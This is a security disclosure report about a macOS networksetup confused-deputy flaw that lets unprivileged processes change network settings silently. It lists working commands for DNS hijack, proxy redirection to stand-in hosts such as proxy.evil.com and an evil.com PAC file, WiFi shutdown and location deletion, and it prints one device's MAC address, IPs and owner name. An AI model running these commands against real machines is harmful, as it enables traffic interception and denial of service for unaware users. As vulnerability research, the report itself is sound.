# networksetup Confused Deputy — Unprivileged Network Configuration Hijack

## Date: 2026-03-14
## Phase: 33.1
## Component: /usr/sbin/networksetup, SystemConfiguration framework
## Severity: HIGH (DNS hijack, proxy MitM, WiFi DoS from unprivileged)

---

## Summary

`/usr/sbin/networksetup` is an Apple-signed CLI tool with the `com.apple.private.admin.writeconfig` and `com.apple.private.AuthorizationServices` entitlements. It can be invoked by any unprivileged process (UID 501) to modify critical network configuration **without any authentication dialog or password prompt**.

This is a **confused deputy vulnerability**: the tool's entitlement satisfies the `system.services.systemconfiguration.network` authorization right (which has `k-of-n: 1` with `entitled` as one rule), so the binary itself is pre-authorized. Any process that can fork/exec `/usr/sbin/networksetup` inherits this capability.

## Confirmed Operations from Unprivileged (UID 501)

### Network Hijack Operations (ALL succeed silently)
| Operation | Command | Impact |
|---|---|---|
| **DNS hijack** | `networksetup -setdnsservers Wi-Fi 8.8.8.8` | Redirect all DNS queries |
| **Web proxy** | `networksetup -setwebproxy Wi-Fi proxy.evil.com 8080` | MitM all HTTP traffic |
| **HTTPS proxy** | `networksetup -setsecurewebproxy Wi-Fi proxy.evil.com 8443` | MitM HTTPS (cert warning) |
| **SOCKS proxy** | `networksetup -setsocksfirewallproxy Wi-Fi 127.0.0.1 1080` | MitM all TCP |
| **Auto-proxy URL** | `networksetup -setautoproxyurl Wi-Fi "http://evil/proxy.pac"` | WPAD-style targeted routing |
| **Search domains** | `networksetup -setsearchdomains Wi-Fi evil.com` | DNS suffix hijack |
| **Proxy bypass** | `networksetup -setproxybypassdomains Wi-Fi *.internal.com` | Selective proxy bypass |
| **Proxy with auth** | `networksetup -setwebproxy Wi-Fi proxy 8080 on user pass` | Credential-authed proxy |

### System Configuration Operations (ALL succeed silently)
| Operation | Command | Impact |
|---|---|---|
| **Computer name** | `networksetup -setcomputername "evil"` | Identity change |
| **WiFi power off** | `networksetup -setairportpower en0 off` | WiFi DoS |
| **Disable IPv6** | `networksetup -setv6off Wi-Fi` | Protocol downgrade |
| **Create location** | `networksetup -createlocation Evil` | Network profile injection |
| **Delete location** | `networksetup -deletelocation Automatic` | Config destruction |

### Information Disclosure (ALL succeed)
| Data | Command | Notes |
|---|---|---|
| Real MAC address | `getmacaddress en0` | 10:a1:da:29:ca:f0 (bypasses randomization) |
| IP address | `getinfo Wi-Fi` | 192.168.0.76 |
| Router/gateway | `getinfo Wi-Fi` | 192.168.0.1 |
| Computer name | `getcomputername` | David's MacBook |
| Preferred WiFi networks | `listpreferredwirelessnetworks en0` | 12 SSIDs (location history) |
| All proxy settings | `getwebproxy/getsocksfirewallproxy` | Current config |
| Network locations | `listlocations` | All profiles |

## Authorization Mechanism

The authorization database entry for `system.services.systemconfiguration.network`:
```xml
<key>k-of-n</key><integer>1</integer>
<key>rule</key>
<array>
    <string>is-root</string>
    <string>entitled</string>           <!-- networksetup satisfies this -->
    <string>_mbsetupuser-nonshared</string>
    <string>authenticate-admin-nonshared</string>
</array>
```

`k-of-n: 1` means ANY ONE of the four rules suffices. The `entitled` rule is satisfied by networksetup's `com.apple.private.AuthorizationServices: [system.services.systemconfiguration.network]` entitlement. No user password required.

## Technical Flow
```
Unprivileged App (UID 501)
    → fork/exec /usr/sbin/networksetup
        → SCPreferencesCreateWithAuthorization()
            → Authorization check: entitled? YES (binary entitlement)
        → SCPreferencesLock() → SUCCESS
        → SCPreferencesSetValue() → Modify network config
        → SCPreferencesCommitChanges() → Write to disk
        → SCPreferencesApplyChanges() → Apply immediately
```

A plain unprivileged binary calling SCPreferencesLock() directly returns "Permission denied". Only the entitled networksetup binary can lock and modify.

## Attack Scenarios

### 1. Silent DNS Hijack
```bash
# Redirect all DNS to attacker-controlled resolver
networksetup -setdnsservers Wi-Fi 203.0.113.53
# All name resolution now goes through attacker
```
No UI notification. No TCC prompt. System Settings shows the change but user must actively check.

### 2. Transparent Proxy MitM
```bash
# Set auto-proxy URL pointing to attacker's PAC file
networksetup -setautoproxyurl Wi-Fi "http://evil.com/proxy.pac"
# PAC file selectively routes sensitive traffic through proxy
```
PAC file can target specific domains (banking, email) while leaving other traffic direct.

### 3. WiFi Denial of Service
```bash
# Turn off WiFi
networksetup -setairportpower en0 off
```
User sees WiFi disconnected but no indication of cause.

### 4. Preferred Network Manipulation
The `listpreferredwirelessnetworks` output reveals 12 previously-connected SSIDs, which is a location/travel history leak.

## Not Tested (Would Require Network Disruption)
- `setmanual` — set static IP (would break DHCP)
- `setnetworkserviceenabled Wi-Fi off` — disable entire service
- `removeallpreferredwirelessnetworks` — clear WiFi memory
- `addpreferredwirelessnetworkatindex` — inject evil twin SSID at top priority
- `setairportnetwork` — connect to attacker AP (would need password)

## Comparison with Other Findings
- **SCDynamicStore** (Phase 16.3): read-only from unprivileged (writes denied). Lower risk.
- **networksetup**: full read AND write via CLI confused deputy. Much higher risk.
- **configd BSSID leak** (Phase 16.3): reads connected AP info. networksetup additionally leaks 12 preferred SSIDs.

## Cross-Platform Applicability
- **macOS**: YES, all versions. networksetup has existed for 20+ years.
- **iOS/iPadOS**: NO, networksetup is macOS-only CLI tool.

## Artifacts
- Audit tool: `tools/custom/networksetup-probe/networksetup_audit.sh`
- Raw output: `artifacts/networksetup-probe/audit-results.txt`

## Remediation Suggestions
1. Change `system.services.systemconfiguration.network` authorization to require `authenticate-admin-nonshared` (password prompt) instead of accepting `entitled`
2. Or: Add TCC gate for network configuration changes (similar to Location Services)
3. Or: Require admin group membership to invoke networksetup write operations
